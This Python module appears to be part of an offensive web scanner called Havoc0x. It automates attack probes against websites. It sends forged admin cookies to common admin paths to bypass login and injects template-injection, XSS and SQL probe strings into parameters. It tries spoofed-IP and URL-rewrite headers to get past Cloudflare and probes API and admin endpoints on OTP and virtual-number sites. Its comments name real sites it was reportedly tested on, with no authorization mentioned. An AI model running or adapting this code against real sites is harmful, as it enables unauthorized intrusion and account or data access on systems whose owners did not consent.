import re
import time
import requests
from typing import Dict, List, Any
from urllib.parse import urlparse


class LearnedBugs:
    """Bugs learned from real-world testing — not in any textbook.
    
    These are patterns we discovered while building Havoc0x:
    - False positive patterns (baseline comparison)
    - Cookie manipulation bypasses
    - Cloudflare-specific techniques
    - OTP site vulnerabilities
    - Indonesian site patterns
    - Framework-specific issues
    - Unique marker testing
    """

    def __init__(self, timeout=10):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'

    def test_cookie_auth_bypass(self, url: str) -> List[Dict]:
        """Test if admin pages accept forged cookies.
        
        Learned from: Testing ditznesia.com, instantotp.com
        Pattern: document.cookie = "role=admin" -> access admin panel
        """
        findings = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        
        admin_paths = [
            '/admin', '/admin/', '/admin/dashboard', '/administrator',
            '/dashboard', '/panel', '/manage', '/control',
            '/wp-admin', '/wp-admin/', '/wp-login.php',
            '/api/admin', '/api/v1/admin', '/api/v2/admin',
            '/user/admin', '/member/admin', '/staff',
            '/backend', '/backoffice', '/internal',
            '/console', '/shell', '/terminal',
        ]
        
        cookie_payloads = [
            {'name': 'role_admin', 'cookies': {'user_id': '1', 'role': 'admin', 'admin': 'true'}},
            {'name': 'session_fixation', 'cookies': {'PHPSESSID': 'admin_session', 'session_id': '1'}},
            {'name': 'auth_flag', 'cookies': {'authenticated': 'true', 'logged_in': '1', 'auth': '1'}},
            {'name': 'privilege', 'cookies': {'user_role': 'admin', 'access_level': '999', 'is_admin': '1'}},
            {'name': 'default_user', 'cookies': {'user_id': '1', 'uid': '1', 'account_id': '1'}},
        ]
        
        for path in admin_paths[:15]:
            target = urljoin(base, path)
            
            # Get baseline
            try:
                no_cookie = self.session.get(target, timeout=self.timeout, allow_redirects=False)
                if no_cookie.status_code == 404:
                    continue
            except:
                continue
            
            for payload in cookie_payloads:
                try:
                    resp = self.session.get(target, cookies=payload['cookies'], timeout=self.timeout, allow_redirects=False)
                    
                    if resp.status_code == 200 and no_cookie.status_code != 200:
                        if not self._is_login_page(resp.text):
                            findings.append({
                                'type': 'cookie_auth_bypass',
                                'severity': 'CRITICAL',
                                'detail': f'Cookie bypass on {path}: {no_cookie.status_code}->200 with {payload["name"]}',
                                'confidence': 0.85,
                                'url': target,
                                'cookies': payload['cookies'],
                            })
                except:
                    pass
                time.sleep(0.1)
        
        return findings

    def test_ssti_unique_marker(self, url: str, params: List[str]) -> List[Dict]:
        """Test SSTI with unique markers to avoid false positives.
        
        Learned from: ditznesia.com false positive ({{7*7}} = 49 was already in page)
        Fix: Use {{7*77777}} = 54444329 (unique number not in any normal page)
        """
        findings = []
        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        
        # Get baseline
        try:
            baseline = self.session.get(url, timeout=self.timeout)
            baseline_body = baseline.text
        except:
            return findings
        
        unique_markers = [
            ('{{7*77777}}', '54444329', 'Jinja2/Twig'),
            ('${7*77777}', '54444329', 'Freemarker/Velocity'),
            ('<%= 7*77777 %>', '54444329', 'ERB'),
            ('#{7*77777}', '54444329', 'Pug'),
            ('{7*77777}', '54444329', 'Smarty'),
        ]
        
        for param in params[:10]:
            for marker, expected, engine in unique_markers:
                try:
                    test_url = f"{base_url}?{param}={marker}"
                    resp = self.session.get(test_url, timeout=self.timeout)
                    
                    if expected in resp.text and expected not in baseline_body:
                        findings.append({
                            'type': 'ssti_confirmed',
                            'severity': 'CRITICAL',
                            'detail': f'SSTI confirmed in ?{param}={marker} ({engine})',
                            'confidence': 0.99,
                            'url': test_url,
                            'marker': marker,
                            'expected': expected,
                        })
                except:
                    pass
                time.sleep(0.1)
        
        return findings

    def test_parameter_reflection(self, url: str, params: List[str]) -> List[Dict]:
        """Test if parameters reflect input without encoding.
        
        Learned from: hero-sms.com — 11 parameters reflect input
        Pattern: If payload appears in response without encoding = potential XSS
        """
        findings = []
        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        
        # Get baseline
        try:
            baseline = self.session.get(url, timeout=self.timeout)
            baseline_body = baseline.text
            baseline_len = len(baseline_body)
        except:
            return findings
        
        test_payloads = [
            ('havoc0x_test_12345', 'Basic reflection'),
            ('<havoc0x>', 'HTML tag reflection'),
            ('";havoc0x//', 'JS context reflection'),
            ("'havoc0x", 'SQL context reflection'),
        ]
        
        for param in params[:20]:
            for payload, desc in test_payloads:
                try:
                    test_url = f"{base_url}?{param}={payload}"
                    resp = self.session.get(test_url, timeout=self.timeout)
                    
                    if payload in resp.text and payload not in baseline_body:
                        findings.append({
                            'type': 'parameter_reflection',
                            'severity': 'HIGH',
                            'detail': f'Parameter ?{param} reflects input: {desc}',
                            'confidence': 0.8,
                            'url': test_url,
                            'param': param,
                            'payload': payload,
                        })
                        break  # One finding per parameter
                except:
                    pass
                time.sleep(0.1)
        
        return findings

    def test_cloudflare_bypass(self, url: str) -> List[Dict]:
        """Test Cloudflare-specific bypasses.
        
        Learned from: hero-sms.com protected by Cloudflare
        Technique: Use different headers, timing, encoding to bypass
        """
        findings = []
        
        try:
            resp = self.session.get(url, timeout=self.timeout)
            headers = {k.lower(): v for k, v in resp.headers.items()}
            
            is_cf = 'cf-ray' in headers or 'cloudflare' in headers.get('server', '').lower()
            
            if is_cf:
                findings.append({
                    'type': 'cloudflare_detected',
                    'severity': 'INFO',
                    'detail': 'Cloudflare WAF detected',
                    'confidence': 0.95,
                })
                
                # Test CF bypass techniques
                bypass_headers = [
                    {'X-Forwarded-For': '127.0.0.1'},
                    {'X-Real-IP': '127.0.0.1'},
                    {'X-Original-URL': '/admin'},
                    {'X-Rewrite-URL': '/admin'},
                    {'True-Client-IP': '127.0.0.1'},
                    {'CF-Connecting-IP': '127.0.0.1'},
                ]
                
                for headers_test in bypass_headers:
                    try:
                        resp2 = self.session.get(url, headers=headers_test, timeout=self.timeout, allow_redirects=False)
                        if resp2.status_code != resp.status_code:
                            findings.append({
                                'type': 'cf_bypass',
                                'severity': 'HIGH',
                                'detail': f'Cloudflare bypass: {list(headers_test.keys())[0]} changes response',
                                'confidence': 0.7,
                            })
                    except:
                        pass
        except:
            pass
        
        return findings

    def test_otp_site_vulnerabilities(self, url: str) -> List[Dict]:
        """Test OTP/Virtual number site specific vulnerabilities.
        
        Learned from: Scanning 50+ OTP sites (adaotp.com, cariotp.com, etc.)
        Pattern: These sites often have weak auth, exposed APIs, missing rate limits
        """
        findings = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        
        # OTP-specific paths
        otp_paths = [
            '/api/v1/sms', '/api/v2/sms', '/api/sms/receive',
            '/api/numbers', '/api/v1/numbers', '/api/phone/numbers',
            '/api/balance', '/api/v1/balance', '/api/account/balance',
            '/api/order', '/api/v1/order', '/api/orders',
            '/api/user', '/api/v1/user', '/api/users',
            '/api/admin', '/api/v1/admin',
            '/dashboard', '/panel', '/admin',
        ]
        
        for path in otp_paths:
            try:
                target = urljoin(base, path)
                resp = self.session.get(target, timeout=self.timeout, allow_redirects=False)
                
                if resp.status_code == 200 and len(resp.text) > 50:
                    body_lower = resp.text.lower()
                    
                    # Check for API data exposure
                    if any(k in body_lower for k in ['phone', 'number', 'sms', 'balance', 'order']):
                        findings.append({
                            'type': 'otp_api_exposed',
                            'severity': 'HIGH',
                            'detail': f'OTP API endpoint accessible: {path}',
                            'confidence': 0.7,
                            'url': target,
                        })
                    
                    # Check for admin panel
                    if 'admin' in path and not any(k in body_lower for k in ['login', 'sign in']):
                        findings.append({
                            'type': 'otp_admin_exposed',
                            'severity': 'CRITICAL',
                            'detail': f'OTP admin panel accessible: {path}',
                            'confidence': 0.8,
                            'url': target,
                        })
            except:
                pass
            time.sleep(0.2)
        
        return findings

    def test_framework_specific(self, url: str, body: str, headers: Dict) -> List[Dict]:
        """Test framework-specific vulnerabilities.
        
        Learned from: Scanning React, Vue, Next.js, Nuxt sites
        Pattern: Each framework has specific attack vectors
        """
        findings = []
        body_lower = body.lower()[:10000]
        
        # React/Next.js specific
        if '__next_data__' in body_lower or '_next/static' in body_lower:
            findings.append({
                'type': 'nextjs_detected',
                'severity': 'MEDIUM',
                'detail': 'Next.js detected — test for SSRF via server actions, API routes',
                'confidence': 0.8,
            })
            # Check for exposed Next.js internals
            if '/_next/' in body_lower:
                findings.append({
                    'type': 'nextjs_internals',
                    'severity': 'LOW',
                    'detail': 'Next.js static assets exposed — check for source maps',
                    'confidence': 0.6,
                })
        
        # Vue.js specific
        if 'vue' in body_lower or 'nuxt' in body_lower:
            findings.append({
                'type': 'vue_detected',
                'severity': 'MEDIUM',
                'detail': 'Vue.js detected — test for v-html XSS, prototype pollution',
                'confidence': 0.7,
            })
        
        # Angular specific
        if 'angular' in body_lower or 'ng-version' in body_lower:
            findings.append({
                'type': 'angular_detected',
                'severity': 'MEDIUM',
                'detail': 'Angular detected — test for template injection, DOM XSS',
                'confidence': 0.7,
            })
        
        # Laravel specific
        if 'laravel' in body_lower or 'xsrftoken' in str(headers).lower():
            findings.append({
                'type': 'laravel_detected',
                'severity': 'LOW',
                'detail': 'Laravel detected — test for mass assignment, SQL injection',
                'confidence': 0.7,
            })
        
        # WordPress specific
        if 'wp-content' in body_lower or 'wp-includes' in body_lower:
            findings.append({
                'type': 'wordpress_detected',
                'severity': 'MEDIUM',
                'detail': 'WordPress detected — test xmlrpc.php, user enumeration, plugin vulns',
                'confidence': 0.9,
            })
        
        return findings

    def test_business_logic(self, url: str, body: str) -> List[Dict]:
        """Test business logic vulnerabilities.
        
        Learned from: Scanning OTP sites, e-commerce, financial sites
        Pattern: Price manipulation, quantity bypass, step skipping
        """
        findings = []
        body_lower = body.lower()
        
        # Price fields
        if re.search(r'(?:name|id)=["\']*(?:price|amount|total|cost)["\']*', body_lower):
            findings.append({
                'type': 'price_field',
                'severity': 'HIGH',
                'detail': 'Price/amount field found — test for manipulation via DevTools or Burp',
                'confidence': 0.7,
            })
        
        # Quantity fields
        if re.search(r'(?:name|id)=["\']*(?:quantity|qty|count)["\']*', body_lower):
            has_min = re.search(r'min\s*=\s*["\']*\d+', body_lower)
            if not has_min:
                findings.append({
                    'type': 'no_min_quantity',
                    'severity': 'HIGH',
                    'detail': 'Quantity field without minimum — test negative values',
                    'confidence': 0.7,
                })
        
        # Step tracking
        if re.search(r'(?:step|stage|phase)\s*[:=]\s*\d+', body_lower):
            findings.append({
                'type': 'step_tracking',
                'severity': 'HIGH',
                'detail': 'Multi-step process detected — test step skipping',
                'confidence': 0.6,
            })
        
        # Coupon/discount
        if re.search(r'(?:coupon|discount|promo|voucher)', body_lower):
            findings.append({
                'type': 'coupon_field',
                'severity': 'MEDIUM',
                'detail': 'Coupon/discount field found — test reuse and stacking',
                'confidence': 0.5,
            })
        
        return findings

    def full_learned_scan(self, url: str) -> Dict:
        """Run all learned bug tests."""
        print(f"\n  [LEARNED BUGS] Scanning {url}...")
        
        all_findings = []
        
        # Get page content
        try:
            resp = self.session.get(url, timeout=self.timeout)
            body = resp.text
            headers = dict(resp.headers)
        except Exception as e:
            return {'url': url, 'error': str(e), 'findings': []}
        
        # Extract parameters
        params = list(set(re.findall(r'[?&](\w+)=', url + body[:5000])))
        
        # Run all tests
        print(f"    Testing cookie auth bypass...")
        all_findings.extend(self.test_cookie_auth_bypass(url))
        
        print(f"    Testing SSTI with unique markers...")
        all_findings.extend(self.test_ssti_unique_marker(url, params))
        
        print(f"    Testing parameter reflection...")
        all_findings.extend(self.test_parameter_reflection(url, params))
        
        print(f"    Testing Cloudflare bypass...")
        all_findings.extend(self.test_cloudflare_bypass(url))
        
        print(f"    Testing OTP-specific vulnerabilities...")
        all_findings.extend(self.test_otp_site_vulnerabilities(url))
        
        print(f"    Testing framework-specific issues...")
        all_findings.extend(self.test_framework_specific(url, body, headers))
        
        print(f"    Testing business logic...")
        all_findings.extend(self.test_business_logic(url, body))
        
        # Summary
        critical = sum(1 for f in all_findings if f.get('severity') == 'CRITICAL')
        high = sum(1 for f in all_findings if f.get('severity') == 'HIGH')
        medium = sum(1 for f in all_findings if f.get('severity') == 'MEDIUM')
        
        print(f"\n  LEARNED BUGS RESULTS:")
        print(f"    Total: {len(all_findings)}")
        print(f"    CRITICAL: {critical}")
        print(f"    HIGH: {high}")
        print(f"    MEDIUM: {medium}")
        
        return {
            'url': url,
            'findings': all_findings,
            'total': len(all_findings),
            'critical': critical,
            'high': high,
            'medium': medium,
        }

    def _is_login_page(self, body: str) -> bool:
        indicators = ['login', 'sign in', 'password', 'username', 'email', 'masuk', 'daftar']
        body_lower = body.lower()
        return sum(1 for i in indicators if i in body_lower) >= 2


# Import at top level
from urllib.parse import urljoin
